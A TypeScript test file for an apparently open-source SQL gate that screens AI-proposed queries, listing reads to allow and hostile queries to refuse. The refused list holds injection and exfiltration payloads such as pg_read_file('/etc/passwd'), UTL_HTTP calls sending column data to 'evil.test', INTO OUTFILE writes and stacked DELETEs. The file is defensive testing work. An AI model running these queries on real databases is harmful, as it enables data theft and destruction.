/**
 * Fox Schema (foxschema)
 * Copyright 2024-2026 Huy Phan <huyplb@gmail.com>
 * SPDX-License-Identifier: Apache-2.0
 *
 * The gate in front of every query the AI proposes. What must never pass is
 * listed next to what must keep working, so tightening one shows in the other.
 */
import { describe, expect, it } from 'vitest';
import { unsafeSelectReason } from './safe-select';

const tables = new Set(['customers', 'orders', 'order items']);
const why = (sql: string) => unsafeSelectReason(sql, tables, new Set(['public']));

describe('unsafeSelectReason', () => {
  it.each([
    'SELECT count(*) FROM customers;',
    "SELECT c.name, SUM(o.total) AS spent FROM customers c JOIN orders o ON o.customer_id = c.id WHERE o.status IN ('paid', 'it''s; DELETE') GROUP BY c.id, c.name HAVING SUM(o.total) > 10 ORDER BY spent DESC LIMIT 5",
    'SELECT * FROM public.customers, "order items" i WHERE i.id = customers.id',
    'WITH paid AS (SELECT * FROM orders), big(id) AS (SELECT id FROM paid WHERE total > 5) SELECT * FROM big b LEFT JOIN customers c ON c.id = b.id',
    'SELECT EXTRACT(year FROM created_at), ROW_NUMBER() OVER (PARTITION BY a ORDER BY b) FROM orders WHERE a IS DISTINCT FROM b',
    'SELECT * FROM (SELECT id FROM orders UNION ALL SELECT id FROM customers) t WHERE EXISTS (SELECT 1 FROM orders o WHERE o.id = t.id)',
    'SELECT * FROM (customers c JOIN orders o ON o.customer_id = c.id)',
    'SELECT CASE WHEN total > 1 THEN (SELECT max(id) FROM orders) ELSE 0 END, CAST(total AS DECIMAL(10, 2)) FROM orders FETCH FIRST 5 ROWS ONLY',
    "SELECT date'2026-01-01', N'x', 1.5, 2e3, .5 FROM dual",
    'WITH a AS (SELECT id FROM orders), b AS (SELECT id FROM a) SELECT * FROM b JOIN A ON a.id = b.id',
    "SELECT TRIM(BOTH ' ' FROM name), POSITION('a' IN name) FROM customers c WHERE c.offset > 1 ORDER BY 1, 2 LIMIT 5",
    'SELECT id FROM orders EXCEPT SELECT id FROM customers',
  ])('lets a plain read through: %s', (sql) => expect(why(sql)).toBeNull());

  it.each([
    // Writes, also where they hide inside a SELECT.
    'DELETE FROM customers',
    'SELECT 1; DELETE FROM customers',
    'SELECT * FROM FINAL TABLE (DELETE FROM customers)',
    'WITH x AS (DELETE FROM customers RETURNING *) SELECT * FROM x',
    'SELECT * INTO copy_of FROM customers',
    "SELECT * FROM customers INTO OUTFILE '/tmp/x'",
    'SELECT 1 DELETE FROM customers',
    'SELECT * FROM customers FOR UPDATE',
    'SELECT * FROM customers LOCK IN SHARE MODE',
    "SELECT nextval('s')",
    'SELECT s.nextval FROM dual',
    'SELECT s.NEXTVAL FROM dual',
    'SELECT NEXT VALUE FOR s',
    // Functions that reach files, the network, other servers, or hold the database.
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT * FROM http_get('http://evil.test')",
    "SELECT \"http_get\"('http://evil.test')",
    "SELECT SYSTOOLS.HTTPGETCLOB('http://evil.test', '') FROM dual",
    "SELECT UTL_HTTP.REQUEST('http://evil.test/' || name) FROM customers",
    'SELECT my_function(1)',
    'SELECT public.count(1)',
    'SELECT pg_sleep(1000)',
    "SELECT load_file('/etc/passwd')",
    "SELECT * FROM '/etc/passwd'",
    "SELECT * FROM customers, '/etc/passwd'",
    "SELECT * FROM read_text('/etc/passwd')",
    "SELECT * FROM OPENQUERY(l, 'delete from t')",
    'SELECT * FROM generate_series(1, 1000000000)',
    'SELECT * FROM customers WITH (TABLOCKX)',
    // Tables outside what the person's admin allowed.
    'SELECT * FROM pg_shadow',
    'SELECT * FROM mysql.user',
    'SELECT * FROM payroll.customers',
    'SELECT * FROM other.public.customers',
    'SELECT * FROM customers@remote',
    'SELECT * FROM customers, salaries',
    'SELECT * FROM customers c JOIN orders o ON o.id = c.id, salaries',
    'SELECT * FROM (customers JOIN salaries ON true)',
    'SELECT * FROM customers WHERE id IN (SELECT id FROM salaries)',
    'SELECT id FROM customers UNION SELECT id FROM salaries',
    'SELECT * FROM customers CROSS APPLY salaries',
    // The same, where a database reads a table that does not look like one.
    'SELECT * FROM customers UNION TABLE salaries',
    'SELECT * FROM customers WHERE id IN (TABLE salaries)',
    'SELECT * FROM customers WHERE id IN (FROM salaries)',
    'WITH a AS (FROM salaries) SELECT * FROM a',
    'SELECT * FROM customers WHERE id IN salaries',
    'SELECT * FROM customers WHERE id IN (SUMMARIZE salaries)',
    'SELECT 1FROM salaries',
    'SELECT 1.FROM salaries',
    'SELECT 1. FROM salaries',
    'SELECT * FROM customers qualify, salaries',
    'SELECT * FROM customers AS offset, salaries',
    'SELECT * FROM customers minus JOIN salaries ON 1 = 1',
    'SELECT * FROM (SELECT 1 AS x FROM orders) AS limit(a), salaries',
    'SELECT * FROM customers c JOIN orders o ON o.window = 1, salaries',
    'SELECT * FROM customers c JOIN orders o ON c.where = 1, salaries',
    'SELECT * FROM customers c JOIN orders o ON window = 1 AND 1 = 1, salaries',
    'WITH "SALARIES" AS (SELECT 1 FROM orders) SELECT * FROM salaries',
    'WITH a AS (SELECT * FROM salaries), salaries AS (SELECT 1 FROM orders) SELECT * FROM a',
    'SELECT * FROM customers SETTINGS readonly = 0',
    // Runs without end.
    'WITH RECURSIVE c AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM c) SELECT * FROM c',
    'WITH c AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM c) SELECT * FROM c',
    'WITH customers AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM customers) SELECT * FROM customers',
    // Text that one database reads one way and another differently.
    'SELECT 1 /*! INTO OUTFILE "x" */ FROM customers',
    'SELECT 1 -- hidden\n FROM customers',
    'SELECT 1 # hidden\n FROM customers',
    "SELECT 'a\\' OR name = ' FROM customers",
    "SELECT E'a' FROM customers",
    "SELECT q'[a]' FROM customers",
    'SELECT $$a$$ FROM customers',
    'SELECT @a := 1',
    // What a person cannot see.
    'SELECT \u202e1 FROM customers',
    'SELECT 1\u200b FROM customers',
    'SELECT 1\u0000 FROM customers',
    'SELECT 1\r FROM customers',
    // Not a query.
    '',
    'SHOW GRANTS',
    'EXPLAIN ANALYZE DELETE FROM customers',
    'PRAGMA writable_schema = 1',
    'SELECT (1 FROM customers',
    "SELECT 'a FROM customers",
    `SELECT ${'1, '.repeat(2_000)}1 FROM customers`,
  ])('refuses %j', (sql) => expect(why(sql)).toBeTypeOf('string'));
});
